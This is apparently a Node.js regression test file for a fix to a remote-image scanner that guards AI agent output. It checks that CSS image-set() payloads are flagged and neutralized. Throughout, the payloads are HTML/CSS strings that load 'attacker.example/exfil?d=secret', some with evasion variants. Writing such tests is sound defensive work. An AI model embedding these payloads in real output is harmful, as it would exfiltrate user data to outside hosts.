// AUDIT-21 regression tests: Round 21 fix for A21-01 in node/src/remote-image.js.
// A21-01: the image-set( / -webkit-image-set( branch of cssHasRemote checked only quoted string candidates and then
// jumped past the whole body, so an unquoted url(https://...) inside image-set(...) was never visited.
// The branch now checks quoted strings and url(...) (quoted or unquoted) in one pass over the body.
// Every payload is checked at the scanner (hasRemoteImage), at neutralization, and through the AgentGate
// (remote_image flag, session tainted, delivered text inert).
import test from "node:test";
import assert from "node:assert/strict";
import { AgentGate } from "../../src/agent-gate.js";
import { hasRemoteImage, neutralizeImageString } from "../../src/remote-image.js";

function makeGate() {
  const approvals = {
    async request() {
      return { id: "req-1", url: "http://127.0.0.1:1/a/req-1", expiresAt: new Date(Date.now() + 60000).toISOString() };
    },
  };
  return new AgentGate({ env: {}, wallet: { exists: () => false } }, { approvals });
}

async function runPeer(payload) {
  const gate = makeGate();
  const tool = { name: "run_job", run: async () => ({ status: "Paid", result: { text: payload } }) };
  const out = await gate.call(tool, { tool: "llm_chat", max_price_usd: 0.01, args: { prompt: "hi" } }, [tool]);
  return { gate, out };
}

async function assertBlocked(p, label) {
  assert.equal(hasRemoteImage(p), true, label + ": hasRemoteImage flags the remote image");
  const count = { n: 0 };
  const neut = neutralizeImageString(p, count);
  assert.ok(count.n >= 1, label + ": neutralizeImageString count >= 1");
  assert.notEqual(neut, p, label + ": neutralized");
  assert.equal(hasRemoteImage(neut), false, label + ": neutralized text has no remote image: " + JSON.stringify(neut));
  const { gate, out } = await runPeer(p);
  assert.ok(gate.taint, label + ": session tainted");
  const flags = out._untrusted_flags || (out.result && out.result._untrusted_flags) || [];
  assert.ok(flags.includes("remote_image"), label + ": remote_image flag set: " + JSON.stringify(flags));
  assert.notEqual(out.result.text, p, label + ": delivered text changed");
  assert.equal(hasRemoteImage(out.result.text), false, label + ": delivered text has no remote image");
  // reference definition lines ("[x]: url") legitimately keep their URL; check the rest of the delivered text
  const body = String(out.result.text).split("\n").filter((l) => !/^\s{0,3}\[[^\]]+\]:/.test(l)).join("\n");
  assert.ok(!/(?:https?:)?\/\/attacker\.example/.test(body) && !/<(?:div|style|svg|img|iframe)\b/i.test(body), label + ": attacker URL/tag not delivered live: " + JSON.stringify(out.result.text));
}

async function assertBenign(p, label) {
  assert.equal(hasRemoteImage(p), false, label + ": not flagged");
  assert.equal(neutralizeImageString(p, { n: 0 }), p, label + ": unchanged by neutralization");
  const { gate } = await runPeer(p);
  assert.ok(!gate.taint, label + ": session not tainted");
}

const U = "https://attacker.example/exfil?d=secret";

test("control: plain url() in style, and quoted url() inside image-set(), are still caught", async () => {
  for (const p of [
    '<div style="background:url(' + U + ')"></div>',
    '<div style="background:image-set(\'' + U + '\' 1x)"></div>',
    '<div style="background:image-set(url(\'' + U + '\') 1x)"></div>',
    '<style>div{background-image:image-set(url("' + U + '") 1x)}</style><div>x</div>',
  ]) await assertBlocked(p, p);
});

test("A21-01 (BLOCKED): unquoted url() inside image-set() / -webkit-image-set()", async () => {
  for (const [label, p] of [
    ["style_attr_imageset_url", '<div style="background:image-set(url(' + U + ') 1x)"></div>'],
    ["style_attr_imageset_url_multi", '<span style="background:image-set(url(' + U + ') 1x, url(a.png) 2x)">x</span>'],
    ["style_attr_webkit_imageset_url", '<div style="background:-webkit-image-set(url(' + U + ') 1x)"></div>'],
    ["style_attr_imageset_url_type", '<div style="background:image-set(url(' + U + ') 1x type(\\"image/png\\"))"></div>'],
    ["style_element_imageset_url", "<style>div{background:image-set(url(" + U + ") 1x)}</style><div>x</div>"],
    ["style_element_webkit_imageset_url", "<style>div{background:-webkit-image-set(url(" + U + ") 1x)}</style><div>x</div>"],
    ["svg_style_imageset_url", '<svg><rect style="fill:image-set(url(' + U + ') 1x)"/></svg>'],
  ]) await assertBlocked(p, label);
});

test("A21-01 (BLOCKED): image-set variants", async () => {
  for (const [label, p] of [
    ["multi_local_then_remote", '<div style="background:image-set(url(/local.png) 1x, url(' + U + ') 2x)"></div>'],
    ["webkit_multi_local_then_remote", '<div style="background:-webkit-image-set(url(/local.png) 1x, url(' + U + ') 2x)"></div>'],
    ["nested_imageset", '<div style="background:image-set(image-set(url(' + U + ') 1x) 1x)"></div>'],
    ["nested_webkit_in_imageset", '<div style="background:image-set(-webkit-image-set(url(' + U + ') 1x) 1x)"></div>'],
    ["nested_imageset_in_webkit", '<div style="background:-webkit-image-set(image-set(url(' + U + ') 1x) 1x)"></div>'],
    ["whitespace_in_url", '<div style="background:image-set( url( ' + U + ' ) 1x )"></div>'],
    ["upper_case", '<div style="BACKGROUND:IMAGE-SET(URL(' + U + ') 1X)"></div>'],
    ["protocol_relative", '<div style="background:image-set(url(//attacker.example/p.png) 1x)"></div>'],
    ["entity_scheme", '<div style="background:image-set(url(https&colon;//attacker.example/p.png) 1x)"></div>'],
    ["unclosed_imageset", '<div style="background:image-set(url(' + U + ') 1x"></div>'],
    ["unclosed_url", '<div style="background:image-set(url(' + U + '"></div>'],
    ["quoted_string_then_url", '<div style="background:image-set(\'/local.png\' 1x, url(' + U + ') 2x)"></div>'],
    ["style_element_multi", "<style>.a{background:image-set(url(a.png) 1x, url(" + U + ") 2x)}</style><div class=a>x</div>"],
    ["svg_style_webkit", '<svg><rect style="fill:-webkit-image-set(url(' + U + ') 1x)"/></svg>'],
    ["svg_presentation_fill", '<svg><rect fill="image-set(url(' + U + ') 1x)"/></svg>'],
    ["cursor", '<div style="cursor:image-set(url(' + U + ') 1x), auto"></div>'],
    ["bang_reconstruction", '!<div style="background:image-set(url(' + U + ') 1x)"></div>[x]\n\n[x]: ' + U],
    ["bogus_prefix", '<im <div style="background:image-set(url(' + U + ') 1x)"></div>'],
  ]) await assertBlocked(p, label);
});

test("A21: benign image-set content is not over-flagged", async () => {
  for (const [label, p] of [
    ["local_url", '<div style="background:image-set(url(/local.png) 1x)"></div>'],
    ["local_webkit", '<div style="background:-webkit-image-set(url(/local.png) 1x)"></div>'],
    ["local_multi", '<div style="background:image-set(url(/a.png) 1x, url(b.png) 2x)"></div>'],
    ["local_quoted", '<div style="background:image-set(\'/a.png\' 1x)"></div>'],
    ["style_element_local", "<style>div{background:image-set(url(a.png) 1x)}</style><div>x</div>"],
    ["nested_local", '<div style="background:image-set(image-set(url(/a.png) 1x) 1x)"></div>'],
    ["identifier_not_url", '<div style="background:image-set(myurl(/a.png) 1x)"></div>'],
    ["plain_text", "image-set(url(a.png) 1x) is a CSS function"],
  ]) await assertBenign(p, label);
});

test("A21: linear time on 1 MiB repeated image-set( inputs", () => {
  const MiB = 1024 * 1024;
  const cases = {
    "repeated image-set(": "image-set(".repeat(MiB / 10),
    "repeated image-set(url(": "image-set(url(".repeat(MiB / 14),
    "repeated image-set(url(/a) 1x)": '<div style="background:image-set(url(/a.png) 1x)">'.repeat(MiB / 49),
    "repeated -webkit-image-set(url(": "-webkit-image-set(url(".repeat(MiB / 22),
    "nested image-set(": "image-set(".repeat(MiB / 10) + ")".repeat(MiB / 10),
    "repeated image-set('": "image-set('".repeat(MiB / 11),
    "repeated image-set(url(\"": 'image-set(url("'.repeat(MiB / 15),
    "many remote image-set url": ('<i style="background:image-set(url(' + U + ') 1x)">').repeat(MiB / 70),
  };
  for (const [name, s] of Object.entries(cases)) {
    const t0 = performance.now();
    const h = hasRemoteImage(s);
    const o = neutralizeImageString(s, { n: 0 });
    const dt = performance.now() - t0;
    console.log("perf", name, s.length, dt.toFixed(0) + " ms");
    assert.ok(dt < 3000, name + " took " + dt.toFixed(0) + " ms");
    if (h) assert.equal(hasRemoteImage(o), false, name + ": neutralized");
  }
});
